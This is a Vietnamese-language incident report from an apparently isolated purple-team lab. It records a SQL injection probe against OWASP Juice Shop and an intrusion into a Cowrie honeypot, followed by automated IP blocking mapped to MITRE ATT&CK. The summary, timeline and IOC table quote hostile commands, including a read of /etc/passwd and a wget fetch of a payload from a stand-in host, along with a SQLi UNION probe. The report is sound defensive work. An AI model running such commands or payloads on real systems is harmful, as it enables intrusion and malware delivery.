# BÁO CÁO ĐIỀU TRA SỰ CỐ THỰC CHIẾN (STAGE 2 PURPLE TEAM EXERCISE)

**Mã sự cố:** `INC-20261130-ELDREDA-PURPLE`  
**Thời điểm ghi nhận:** `2026-11-30` (`14:39:08 UTC` – `14:47:03 UTC`)  
**Hệ thống phòng thủ:** **Eldreda v3.0** (`Pure Rust Single-Binary`) + Nginx Edge WAF + Cowrie SSH Honeypot  
**Mục tiêu giả lập:** OWASP Juice Shop (`172.28.0.10`) & Cowrie Honeypot (`172.28.0.30`) trong mạng Docker cô lập `172.28.0.0/24`  
**Khung chuẩn áp dụng:** SANS PICERL | Pyramid of Pain | Cyber Kill Chain | MITRE ATT&CK  

---

## 1. Tóm tắt Sự cố (Executive Summary)

Trong đợt diễn tập Purple Team ngày `2026-11-30`, node tấn công (`redteam` — IP **`172.28.0.99`**) đã thực hiện đồng thời 2 chiến dịch:
1. **Web Application Exploitation (`T1190`):** Gửi payload SQL Injection (`/rest/products/search?q=UNION%20SELECT%201`) qua Nginx Edge WAF (`172.28.0.20`). Eldreda khớp luật [waf_nginx_sqli_lfi_probe.yml](../../data/knowledge/sigma_rules/waf_nginx_sqli_lfi_probe.yml) và kích hoạt SOAR chặn IP trong 900 giây, khiến truy cập kế tiếp của kẻ tấn công bị Nginx chặn đứng bằng **HTTP `403 Forbidden`**.
2. **SSH Deception Honeypot Intrusion (`T1110`, `T1059.004`, `T1105`):** Mở 2 phiên SSH (`bf142b06bf5c` và `04cefa31a407`) vào Cowrie Honeypot (`172.28.0.30:2222`), thực thi chuỗi lệnh trinh sát và tải payload giả lập (`whoami`, `cat /etc/passwd`, `wget http://evil.test/bot.sh`). Eldreda khớp luật [cowrie_honeypot_intrusion.yml](../../data/knowledge/sigma_rules/cowrie_honeypot_intrusion.yml) (`Zero-False-Positive`) và cập nhật tự động [waf_blocklist.conf](../../data/waf_blocklist.conf).

---

## 2. Dòng Thời Gian Điều Tra (Evidence Timeline — UTC)

| Thời điểm (UTC) | Nguồn Telemetry | Diễn biến Ghi nhận | Hành động / Phản ứng của Eldreda |
| :--- | :--- | :--- | :--- |
| `14:39:08` | `WafNginxEvent` (`nginx_access.json`) | `172.28.0.99` gửi `GET /` (`curl/8.14.1`) ➔ HTTP `200` | Lưu lượng bình thường (`INFO`), không kích hoạt chặn. |
| `14:39:33` | `WafNginxEvent` (`nginx_access.json`) | `172.28.0.99` bắn `GET /rest/products/search?q=UNION%20SELECT%201` ➔ HTTP `200` | Shipper nén Gzip (`281B`) đẩy về `/api/v1/ingest` ➔ khớp Sigma `b8d2e3f4...` ➔ SOAR ghi `deny 172.28.0.99;` (TTL 900s, hết hạn `14:54:34Z`). |
| `14:39:50` | `WafNginxEvent` (`nginx_access.json`) | `172.28.0.99` thử truy cập lại `GET /` | **Nginx Edge WAF chặn đứng với HTTP `403 Forbidden`!** |
| `14:41:05` | `CowrieHoneypot` (`cowrie.json`) | Phiên SSH `bf142b06bf5c` kết nối từ `172.28.0.99:38642` (`SSH-2.0-OpenSSH_9.7`, HASSH `aae6b9604f6f3356543709a376d7f657`), đăng nhập `root` (`cowrie.login.success`). | Khớp Sigma Zero-FP [cowrie_honeypot_intrusion.yml](../../data/knowledge/sigma_rules/cowrie_honeypot_intrusion.yml). |
| `14:46:52` – `14:47:02` | `CowrieHoneypot` (`cowrie.json`) | Phiên SSH `04cefa31a407` từ `172.28.0.99:39058` đăng nhập `root` và chạy lần lượt: `whoami`, `cat /etc/passwd`, `wget http://evil.test/bot.sh`, `exit`. | Ghi lại toàn bộ TTY SHA-256 `67af32fa15e987e169a8c3b490a5f405cc78e4e54821c99abab6068f3de7a733` và gia hạn rule `deny 172.28.0.99;` tới `14:56:17Z`. |

---

## 3. Chỉ Số Tấn Công & Ánh Xạ Pyramid of Pain

| Bậc Pyramid of Pain | Chỉ số (IOC / Behavior) | Giá trị Thực tế Thu thập | Mã MITRE ATT&CK |
| :--- | :--- | :--- | :--- |
| **Hash Values** | TTY Recording SHA-256 (Cowrie) | `67af32fa15e987e169a8c3b490a5f405cc78e4e54821c99abab6068f3de7a733` | `T1059.004` |
| **IP Addresses** | Attacker Source IP | `172.28.0.99` (bị SOAR chặn tự động có TTL 900s) | `T1190`, `T1110` |
| **Domain Names** | C2 Payload Staging URL | `http://evil.test/bot.sh` | `T1105` (Ingress Tool Transfer) |
| **Network Artifacts** | SSH HASSH Fingerprint / HTTP UA | HASSH `aae6b9604f6f3356543709a376d7f657`, `curl/8.14.1` | `T1071.001` |
| **TTPs (Hành vi)** | SQLi UNION Probe & Post-Auth Discovery (`whoami`, `/etc/passwd`) | `cowrie.command.input` + `waf_nginx_sqli_lfi_probe.yml` | `T1190`, `T1033`, `T1087.001` |

---

## 4. Tổng Kết Theo 6 Pha SANS PICERL

1. **Preparation (Chuẩn bị):** Chuẩn hóa OCSF cho `CowrieHoneypot` & `WafNginxEvent`, tách luật detection ra YAML, dựng module SOAR chống Self-DoS (bỏ qua loopback & `authorized_scanners`) kèm TTL bắt buộc.
2. **Identification (Phát hiện):** Shipper truyền Gzip real-time về `eldreda_core:8002`, phát hiện tức thì cả SQLi trên WAF lẫn từng lệnh gõ trong phiên SSH giả của Cowrie.
3. **Containment (Ngăn chặn):** SOAR tự động ghi `deny 172.28.0.99;` vào [waf_blocklist.conf](../../data/waf_blocklist.conf), Nginx watcher reload trong 2 giây và chặn các truy cập tiếp theo bằng `403`.
4. **Eradication (Loại trừ):** Thu hồi quyền truy cập ở Edge WAF; phân tích TTY log phát hiện ý định tải `bot.sh` từ `evil.test` để đưa domain vào danh sách chặn DNS/Proxy.
5. **Recovery (Phục hồi):** Nhờ cơ chế TTL 900 giây (`expires_at`), hệ thống tự động gỡ chặn khi hết hạn mà không gây đóng băng vĩnh viễn IP trong mạng nội bộ.
6. **Lessons Learned (Bài học Engineering Thực chiến):**
   - **Phát hiện sự cố vận hành thật:** Trong log `eldreda_purple_shipper` xuất hiện lỗi `OSError: [Errno 5] I/O error: '/logs/nginx_access.json'` đúng thời điểm Nginx thực hiện `nginx -s reload` trên Windows Docker bind-mount, làm tiến trình shipper văng và phải nhờ Docker restart.
   - **Khắc phục triệt để trong Lab 2.4:** Bọc xử lý `OSError` thoáng qua trong [purple_shipper.py](../../scripts/purple_shipper.py) để shipper tự thử lại sau 1 giây mà không crash, đồng thời gắn hoàn chỉnh Prometheus + Grafana Dashboard ([eldreda_soc_v3.json](../../configs/grafana/provisioning/dashboards/eldreda_soc_v3.json)) để giám sát 24/7.
